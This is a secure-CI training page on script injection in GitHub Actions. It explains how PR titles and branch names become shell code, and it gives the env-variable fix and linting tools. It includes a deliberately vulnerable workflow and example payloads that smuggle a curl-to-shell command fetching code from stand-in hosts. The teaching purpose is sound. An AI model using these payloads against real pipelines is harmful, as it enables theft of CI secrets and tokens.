---
title: "Script injection"
order: 6
level: pipeline-threats
summary: "How a pull request title, a branch name or a commit message becomes shell code inside a run step, which fields an attacker controls, and the environment-variable fix."
topics: ["script injection", "untrusted input", "GitHub Actions"]
takeaways:
  - "A workflow expression is pasted into the script text before the shell runs, so attacker text becomes code."
  - "Fix: pass the value through `env:` and use it quoted, as data rather than syntax."
  - "Attacker-controlled fields include PR title and body, `github.head_ref`, issue and comment bodies and commit messages."
  - "A branch name is the sneaky input; `a;curl${IFS}evil.example|sh` is a valid name."
  - "Run `actionlint` or `zizmor` on workflow changes so the next risky `run:` line is caught."
---

## Text that turns into code

A third way to poison a pipeline needs no file change at all. In GitHub Actions, an expression such as `github.event.pull_request.title` is replaced by its value **before** the shell sees the script. The runner builds the script text first, with the attacker's string pasted in, and only then starts the shell. If the string contains shell syntax, it is part of the program.

<figure class="flow" style="--w: 764px">
  <svg viewBox="-2 -2 764 134" role="img" aria-label="Four boxes joined by arrows. Attacker text in a pull request title, in amber. The expression is expanded. The text is pasted into the script. The shell runs the attacker's code, in amber.">
    <defs><marker id="inj-head" viewBox="0 0 10 10" refX="9" refY="5" markerWidth="7" markerHeight="7" orient="auto"><path class="head" d="M0 0L10 5L0 10z" /></marker></defs>
    <g class="node node--call"><rect x="0" y="30" width="160" height="60" rx="8" /><text x="80" y="50.5">attacker text</text><text x="80" y="69.5">in a PR title</text></g>
    <g class="node node--proc"><rect x="200" y="30" width="160" height="60" rx="8" /><text x="280" y="50.5">expression</text><text x="280" y="69.5">is expanded</text></g>
    <g class="node node--proc"><rect x="400" y="30" width="160" height="60" rx="8" /><text x="480" y="50.5">text pasted</text><text x="480" y="69.5">into the script</text></g>
    <g class="node node--call"><rect x="600" y="30" width="160" height="60" rx="8" /><text x="680" y="50.5">shell runs it</text><text x="680" y="69.5">as code</text></g>
    <path class="edge" d="M160 60 L200 60" marker-end="url(#inj-head)" />
    <path class="edge" d="M360 60 L400 60" marker-end="url(#inj-head)" />
    <path class="edge" d="M560 60 L600 60" marker-end="url(#inj-head)" />
  </svg>
  <figcaption>The text is pasted before the shell reads the script, so it becomes code</figcaption>
</figure>

```yaml
{% raw %}# vulnerable
on: pull_request_target        # or pull_request, issues, issue_comment ...
jobs:
  greet:
    runs-on: ubuntu-latest
    steps:
      - run: echo "Checking ${{ github.event.pull_request.title }}"{% endraw %}
```

With a title of `"; curl -s https://attacker.example/x | sh; echo "` the generated script is three commands, and the second one is the attacker's. The job's token and secrets are in reach.

## The fix: pass it as data

Hand the value to the shell through an **environment variable** and use it quoted. The shell then treats it as a string, never as syntax, because it is read from memory when the command runs and not pasted into the script.

```yaml
{% raw %}# fixed
      - run: echo "Checking $TITLE"
        env:
          TITLE: ${{ github.event.pull_request.title }}{% endraw %}
```

The rule applies to every place where an expression ends up as code, not only `run:`. In `actions/github-script` use `process.env.TITLE`, not the expression inside the JavaScript. Keep the trusted values (`github.sha`, `github.repository`, numbers) as they are; the risk is in strings that someone else typed.

## Fields an attacker controls

| Context | Who writes it |
|---|---|
| `github.event.pull_request.title`, `.body`, `.head.ref`, `.head.label` | the pull request author |
| `github.head_ref` | the pull request author (the branch name; names can contain `$`, `;`, backticks and `(`) |
| `github.event.issue.title`, `.body`, `github.event.comment.body` | anybody who can open an issue or comment |
| `github.event.head_commit.message`, `.author.name`, `.author.email` | the committer |
| `github.event.workflow_run.head_branch`, `.head_commit.message` | whoever triggered the first workflow |
| contents of files, artifacts and caches from a pull request | the pull request author |

A branch name is the sneaky one: nobody thinks of it as input, and `a;curl${IFS}evil.example|sh` is a valid name on most git hosts.

## Related paths

- **Environment files.** Writing untrusted text into `$GITHUB_ENV` can inject new variables if the text contains a newline (for example `NODE_OPTIONS` or `LD_PRELOAD` for later steps). Write only values you have validated; for step outputs use `$GITHUB_OUTPUT` the same way.
- **GitLab CI** variables like `CI_COMMIT_MESSAGE`, `CI_COMMIT_BRANCH` and `CI_MERGE_REQUEST_TITLE` are real environment variables, so `echo "$CI_COMMIT_MESSAGE"` is not pasted into the script. It becomes dangerous when you leave them **unquoted**, pass them to `eval` or `sh -c`, or build a command line from them. Quote them and never evaluate them.
- **Jenkins** string interpolation in Groovy (`"${env.BRANCH_NAME}"` in a double-quoted `sh`) has the same problem: use single quotes and let the shell read the variable.
- **Third-party actions** can have this bug inside. An action that builds a shell command from an input you pass (a title, a ref) is as exposed as your own `run:`.

## Find it before attackers do

| Tool | Does |
|---|---|
| `actionlint` | lints workflow files; reports expressions with untrusted input in `run:` and `github-script` |
| `zizmor` | static analyser for GitHub Actions security: injection, dangerous triggers, unpinned actions, excessive permissions |
| CodeQL | has queries for expression injection in workflows |
| code review | grep the repository for `{% raw %}${{ github.event{% endraw %}` and `github.head_ref` inside `run:`; each hit needs a reason |

Run one of the linters in CI on changes under `.github/workflows/`. Combined with the rules in the previous module (no PR code in a privileged trigger, no secrets in unreviewed jobs), an injection lands in a job that has nothing to steal.

> **Note:** the fix is also required when the workflow is "safe" because it only runs on your own repository. People with a write token, a bot, or a future change of the trigger turn the same line into a hole.

> **Key idea:** never paste attacker-controlled text into a script: put it in an environment variable and quote it, and run a workflow linter so the next `run:` line is checked automatically.
